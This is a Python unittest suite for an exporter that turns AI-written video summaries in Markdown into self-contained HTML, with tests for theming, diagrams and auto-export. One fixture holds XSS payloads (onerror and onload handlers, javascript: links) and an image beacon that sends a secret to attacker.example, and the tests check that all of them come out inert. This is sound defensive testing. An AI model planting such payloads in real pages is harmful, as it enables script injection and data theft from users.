"""v1.5.0 Phase 1 - the standalone editorial HTML exporter."""

from __future__ import annotations

import re
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest.mock import patch

SRC = Path(__file__).resolve().parents[1] / "src"
TESTS = Path(__file__).resolve().parent
for _path in (SRC, TESTS):
    if str(_path) not in sys.path:
        sys.path.insert(0, str(_path))

import config_manager  # noqa: E402
import flowchart_spec  # noqa: E402
import html_exporter  # noqa: E402
import orchestration  # noqa: E402
import summarizer  # noqa: E402
import ui_bridge  # noqa: E402
from test_diagram_suite_p3 import GALLERY  # noqa: E402

SOURCE_URL = "https://www.youtube.com/watch?v=abcdefghijk"

SUMMARY_MD = f"""# Summary: Vector Export

- **Title:** Vector Export
- **Channel:** ChannelA
- **Date:** 2026-12-07
- **Source URL:** {SOURCE_URL}
- **Preset:** Exhaustive Analyst [Exhaustive]

---

## Key Ideas

The system keeps the Markdown portable while the HTML export is self-contained.

```mermaid
%% editorial: architecture
flowchart TD
  subgraph edge [Edge]
    A["Browser"] --> B["CDN"]
  end
  subgraph core [Core]
    B --> C["API"]
  end
```

## Unsupported Types

```mermaid
gantt
  title A plan
  section One
  Task :a1, 2026-01-01, 30d
```

### Inline Code

Run `py -3.12 src/main.py` to start.
"""

HOSTILE_BODY = """
## Hostile content

<img src=x onerror="alert(1)">

<svg onload="alert(2)"></svg>

<style>body { display: none; }</style>

[click me](javascript:alert(3))

![beacon](http://attacker.example/p?d=secret)

<a href="javascript:alert(4)">raw link</a>
"""

MINIMAL_DIAGRAM = {
    "schema": 1,
    "title": "Flow One",
    "direction": "TD",
    "nodes": [
        {"id": "a", "label": "Start"},
        {"id": "b", "label": "Done"},
    ],
    "edges": [{"from": "a", "to": "b"}],
}


def _write_summary(
    root: Path,
    text: str = SUMMARY_MD,
    name: str = "2026-12-07 - Vector Export [Exhaustive].md",
) -> Path:
    directory = root / "Output" / "ChannelA" / "Summary"
    directory.mkdir(parents=True, exist_ok=True)
    path = directory / name
    path.write_text(text, encoding="utf-8")
    return path


class HtmlExporterTests(unittest.TestCase):
    def setUp(self):
        self.temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self.temporary.cleanup)
        # Canonical long form: the CI temp root can be an 8.3 short path.
        self.root = Path(self.temporary.name).resolve()
        self.output = self.root / "Output"
        self.md = _write_summary(self.root)
        self.text = self.md.read_text(encoding="utf-8")

    def _export(self, **options):
        kwargs = {"output_root": self.output, "theme": "light"}
        kwargs.update(options)
        return html_exporter.export_markdown_to_html(self.md, **kwargs)

    def _html(self, **options) -> str:
        result = self._export(**options)
        self.assertTrue(result.ok, result.message)
        return Path(result.path).read_text(encoding="utf-8")

    # -- file contract -------------------------------------------------------
    def test_export_writes_one_self_contained_html_beside_the_summary(self):
        result = self._export()
        self.assertTrue(result.ok, result.message)
        expected = (
            self.output / "ChannelA" / "Summary"
            / "2026-12-07 - Vector Export [Exhaustive].html"
        )
        self.assertEqual(Path(result.path), expected)
        self.assertTrue(expected.is_file())
        html = expected.read_text(encoding="utf-8")
        self.assertTrue(html.startswith("<!DOCTYPE html>"))
        self.assertIn("<style>", html)
        self.assertIn("<script>", html)
        self.assertNotIn("<link", html)
        self.assertNotIn("<script src", html)
        self.assertNotIn("<img", html)
        # The source Markdown is never modified.
        self.assertEqual(self.md.read_text(encoding="utf-8"), self.text)

    def test_missing_source_fails_without_writing(self):
        result = html_exporter.export_markdown_to_html(
            self.root / "Output" / "missing.md", output_root=self.output
        )
        self.assertFalse(result.ok)

    def test_destination_outside_the_output_root_is_rejected(self):
        outside = self.root / "elsewhere" / "x.html"
        result = self._export(destination=outside)
        self.assertFalse(result.ok)
        self.assertFalse(outside.exists())

    def test_explicit_destination_inside_the_root_is_honoured(self):
        target = self.output / "ChannelA" / "Summary" / "custom.html"
        result = self._export(destination=target)
        self.assertTrue(result.ok, result.message)
        self.assertEqual(Path(result.path), target.resolve())
        self.assertTrue(target.is_file())

    # -- offline / self-contained --------------------------------------------
    def test_no_external_network_urls_except_the_video_source(self):
        html = self._html()
        remainder = html.replace(SOURCE_URL, "")
        self.assertIsNone(re.search(r"https?://", remainder))
        self.assertIn('rel="noreferrer noopener"', html)

    # -- diagrams through the existing seam ----------------------------------
    def test_editorial_diagram_is_inline_vector_with_light_and_dark_slots(self):
        html = self._html()
        self.assertGreaterEqual(html.count("<svg"), 2)
        self.assertIn('data-skill="architecture"', html)
        self.assertIn('class="diagram-light"', html)
        self.assertIn('class="diagram-dark"', html)
        self.assertIn("#f5f5f5", html)  # light diagram paper
        self.assertIn("#1b1917", html)  # dark diagram paper
        self.assertNotIn("flowchart TD", html)

    def test_unsupported_mermaid_is_a_styled_source_block(self):
        html = self._html()
        self.assertIn('class="mermaid-source"', html)
        self.assertIn("gantt", html)
        self.assertNotIn("<p>gantt", html)

    def test_all_18_skills_and_legacy_flowchart_render_without_raw_mermaid(self):
        fences = "\n\n".join(
            f"## {skill}\n\n```mermaid\n{source}\n```" for skill, source in GALLERY.items()
        )
        legacy = '## Legacy\n\n```mermaid\nflowchart TD\n  A["One"] --> B["Two"]\n```'
        header = SUMMARY_MD.split("---", 1)[0]
        md = _write_summary(
            self.root,
            header + "\n---\n\n" + fences + "\n\n" + legacy + "\n",
            name="2026-12-07 - Gallery [Exhaustive].md",
        )
        result = html_exporter.export_markdown_to_html(md, output_root=self.output)
        self.assertTrue(result.ok, result.message)
        html = Path(result.path).read_text(encoding="utf-8")
        self.assertEqual(html.count('class="diagram-light"'), 19)
        self.assertEqual(html.count('class="diagram-dark"'), 19)
        self.assertNotIn('class="mermaid-source"', html)
        for skill in GALLERY:
            self.assertIn(f'data-skill="{skill}"', html)

    def test_flowchart_json_payload_renders_vector_diagrams_and_drops_preview(self):
        payload = flowchart_spec.encode_flowchart_payload([MINIMAL_DIAGRAM])
        header = SUMMARY_MD.split("---", 1)[0]
        text = (
            header
            + "\n---\n\n"
            + "<!-- yt-flowchart-preview:start -->\n"
            + '```mermaid\nflowchart TD\n  a["Start"] --> b["Done"]\n```\n'
            + "<!-- yt-flowchart-preview:end -->\n\n"
            + "<details>\n<summary>Diagram source</summary>\n\n"
            + payload
            + "\n</details>\n"
        )
        md = _write_summary(
            self.root, text, name="2026-12-07 - Payload [Flowchart].md"
        )
        result = html_exporter.export_markdown_to_html(md, output_root=self.output)
        self.assertTrue(result.ok, result.message)
        html = Path(result.path).read_text(encoding="utf-8")
        self.assertEqual(html.count('class="diagram-light"'), 1)
        self.assertEqual(html.count('class="diagram-dark"'), 1)
        self.assertIn('data-skill="flowchart"', html)
        self.assertNotIn("yt-flowchart-preview", html)
        self.assertNotIn("yt-flowchart-json", html)

    # -- hostile LLM output --------------------------------------------------
    def test_hostile_summary_content_is_inert_in_the_exported_html(self):
        header = SUMMARY_MD.split("---", 1)[0]
        md = _write_summary(
            self.root,
            header + "\n---\n\n" + HOSTILE_BODY,
            name="2026-12-07 - Hostile [Exhaustive].md",
        )
        result = html_exporter.export_markdown_to_html(md, output_root=self.output)
        self.assertTrue(result.ok, result.message)
        html = Path(result.path).read_text(encoding="utf-8")
        self.assertNotIn("<img", html)
        self.assertNotIn("attacker.example", html)
        self.assertIsNone(
            re.search(r"(?i)<[a-z][^>]*\bon[a-z]+\s*=", html), "live event handler"
        )
        self.assertIsNone(
            re.search(r'(?i)href="\s*(?:javascript|vbscript|data):', html),
            "dangerous link scheme",
        )
        # The payload stays readable as inert text instead of vanishing.
        self.assertIn("&lt;img", html)
        self.assertIn("&lt;svg", html)
        self.assertIn("[image: beacon]", html)

    def test_source_url_link_only_accepts_http_schemes(self):
        header = SUMMARY_MD.replace(SOURCE_URL, "javascript:alert(1)").split("---", 1)[0]
        md = _write_summary(
            self.root,
            header + "\n---\n\n## Body\n",
            name="2026-12-07 - Bad URL [Exhaustive].md",
        )
        result = html_exporter.export_markdown_to_html(md, output_root=self.output)
        self.assertTrue(result.ok, result.message)
        html = Path(result.path).read_text(encoding="utf-8")
        self.assertNotIn("javascript:alert", html)

    # -- reader ergonomics ---------------------------------------------------
    def test_reader_chrome_theme_tokens_and_print_stylesheet(self):
        html = self._html()
        for needle in (
            '<html lang="en" data-theme="light">',
            ":root",
            '[data-theme="dark"]',
            "prefers-color-scheme",
            "localStorage",
            "@media print",
            'href="#key-ideas"',
            'class="copy-btn"',
            "ChannelA",
            "Exhaustive Analyst",
            "Exported",
        ):
            self.assertIn(needle, html)

    def test_theme_argument_sets_the_initial_document_theme(self):
        html = self._html(theme="dark")
        self.assertIn('<html lang="en" data-theme="dark">', html)


class HtmlAutoExportTests(unittest.TestCase):
    def setUp(self):
        self.temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self.temporary.cleanup)
        # Canonical long form: the CI temp root can be an 8.3 short path.
        self.root = Path(self.temporary.name).resolve()
        self.output = self.root / "Output"
        self.summary = self.output / "ChannelA" / "Summary" / "2026-12-07 - Alpha [Exhaustive].md"
        self.summary.parent.mkdir(parents=True)
        self.summary.write_text("# Summary\n\nBody\n", encoding="utf-8")
        self.transcript = self.output / "ChannelA" / "Transcript" / "2026-12-07 - Alpha.md"
        self.transcript.parent.mkdir(parents=True)
        self.transcript.write_text("# Transcript\n", encoding="utf-8")
        self.result = summarizer.SummaryResult(
            "success", self.transcript, self.summary, "exhaustive", "Exhaustive", 1, "ok"
        )

    def test_ai_export_html_defaults_off_and_coerces_booleans(self):
        self.assertIs(config_manager.DEFAULT_CONFIG["ai_export_html"], False)
        self.assertIs(config_manager.normalize_config({})[0]["ai_export_html"], False)
        self.assertIs(
            config_manager.normalize_config({"ai_export_html": "true"})[0]["ai_export_html"],
            True,
        )
        self.assertIs(
            config_manager.normalize_config({"ai_export_html": 0})[0]["ai_export_html"],
            False,
        )

    def test_post_download_ai_exports_html_when_enabled(self):
        calls: list[dict] = []

        def fake_html(*args, **kwargs):
            calls.append({"args": args, "kwargs": kwargs})
            return html_exporter.HtmlExportResult(True, self.summary.with_suffix(".html"), "ok")

        config = {
            "ai_export_html": True,
            "ai_export_pdf": False,
            "output_dir": str(self.output),
        }
        produced = orchestration.run_post_download_ai(
            self.transcript,
            config,
            summarize_fn=lambda *args, **kwargs: self.result,
            html_fn=fake_html,
        )
        self.assertTrue(produced)
        self.assertEqual(len(calls), 1)
        self.assertEqual(Path(calls[0]["args"][0]), self.summary)
        self.assertEqual(Path(calls[0]["kwargs"]["output_root"]), self.output.resolve())

    def test_post_download_ai_skips_html_when_disabled(self):
        calls: list[object] = []
        produced = orchestration.run_post_download_ai(
            self.transcript,
            {"ai_export_html": False, "ai_export_pdf": False, "output_dir": str(self.output)},
            summarize_fn=lambda *args, **kwargs: self.result,
            html_fn=lambda *args, **kwargs: calls.append(args),
        )
        self.assertTrue(produced)
        self.assertEqual(calls, [])


def wait_until(predicate, timeout: float = 4.0, interval: float = 0.02) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        if predicate():
            return True
        time.sleep(interval)
    return predicate()


class HtmlBridgeExportTests(unittest.TestCase):
    def setUp(self):
        self.temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self.temporary.cleanup)
        self.root = Path(self.temporary.name)
        self.output = self.root / "Output"
        self.summary_dir = self.output / "ChannelA" / "Summary"
        self.summary_dir.mkdir(parents=True)
        self.md = self.summary_dir / "2026-12-07 - Alpha [Exhaustive].md"
        self.md.write_text("# Summary\n\nBody\n", encoding="utf-8")
        self.events: list[tuple[str, dict]] = []
        self.bridge = ui_bridge.UiBridge(
            config={"output_dir": str(self.output)},
            emit=lambda kind, payload: self.events.append((kind, payload)),
        )

    def _done(self) -> bool:
        stages = [
            payload.get("stage")
            for kind, payload in self.events
            if kind == "job_state"
        ]
        return "done" in stages or "error" in stages

    def _stages(self) -> list[str]:
        return [
            payload.get("stage") for kind, payload in self.events if kind == "job_state"
        ]

    def test_export_markdown_to_html_runs_async_and_reports_result(self):
        target = self.md.with_suffix(".html")
        target.write_text("<!DOCTYPE html>\n", encoding="utf-8")
        success = html_exporter.HtmlExportResult(True, target, "ok")
        with patch.object(
            ui_bridge.html_exporter, "export_markdown_to_html", return_value=success
        ) as export:
            response = self.bridge.export_markdown_to_html(str(self.md), "dark")
            self.assertTrue(response["ok"], response)
            self.assertTrue(response["data"]["started"], response)
            self.assertTrue(wait_until(self._done, timeout=3.0), self.events)
        self.assertIsNone(self.bridge.job_controller.active_job)
        export.assert_called_once()
        self.assertEqual(export.call_args.kwargs.get("theme"), "dark")
        stages = self._stages()
        self.assertIn("exporting_html", stages)
        self.assertIn("done", stages)
        done = next(
            payload
            for kind, payload in self.events
            if kind == "job_state" and payload.get("stage") == "done"
        )
        self.assertEqual(done["result_path"], str(target.resolve()))
        self.assertTrue(any(kind == "library_updated" for kind, _ in self.events))

    def test_export_markdown_to_html_rejects_paths_outside_the_output_root(self):
        outside = self.root / "outside.md"
        outside.write_text("# Outside\n", encoding="utf-8")
        response = self.bridge.export_markdown_to_html(str(outside))
        self.assertFalse(response["ok"], response)
        self.assertIsNone(self.bridge.job_controller.active_job)

    def test_summary_batch_auto_exports_html_when_enabled(self):
        self.bridge.config = {**self.bridge.config, "ai_export_html": True}
        result = summarizer.SummaryResult(
            "success", self.md, self.md, "exhaustive", "Exhaustive", 1, "ok"
        )
        exported = html_exporter.HtmlExportResult(True, self.md.with_suffix(".html"), "ok")
        with patch.object(config_manager, "save_config", side_effect=lambda cfg: cfg), patch.object(
            ui_bridge.summarizer, "summarize_paths", return_value=[result]
        ), patch.object(
            ui_bridge.html_exporter, "export_markdown_to_html", return_value=exported
        ) as export:
            response = self.bridge.start_summary_batch(
                [str(self.md)], "exhaustive", None, False, False
            )
            self.assertTrue(response["ok"], response)
            self.assertTrue(wait_until(self._done, timeout=3.0), self.events)
        export.assert_called_once()
        self.assertIn("exporting_html", self._stages())

    def test_export_markdown_to_html_releases_lock_on_failure(self):
        failure = html_exporter.HtmlExportResult(False, None, "HTML failed")
        with patch.object(
            ui_bridge.html_exporter, "export_markdown_to_html", return_value=failure
        ):
            response = self.bridge.export_markdown_to_html(str(self.md))
            self.assertTrue(response["ok"], response)
            self.assertTrue(wait_until(self._done, timeout=3.0), self.events)
        self.assertIsNone(self.bridge.job_controller.active_job)
        stages = self._stages()
        self.assertIn("exporting_html", stages)
        self.assertIn("error", stages)


if __name__ == "__main__":
    unittest.main()
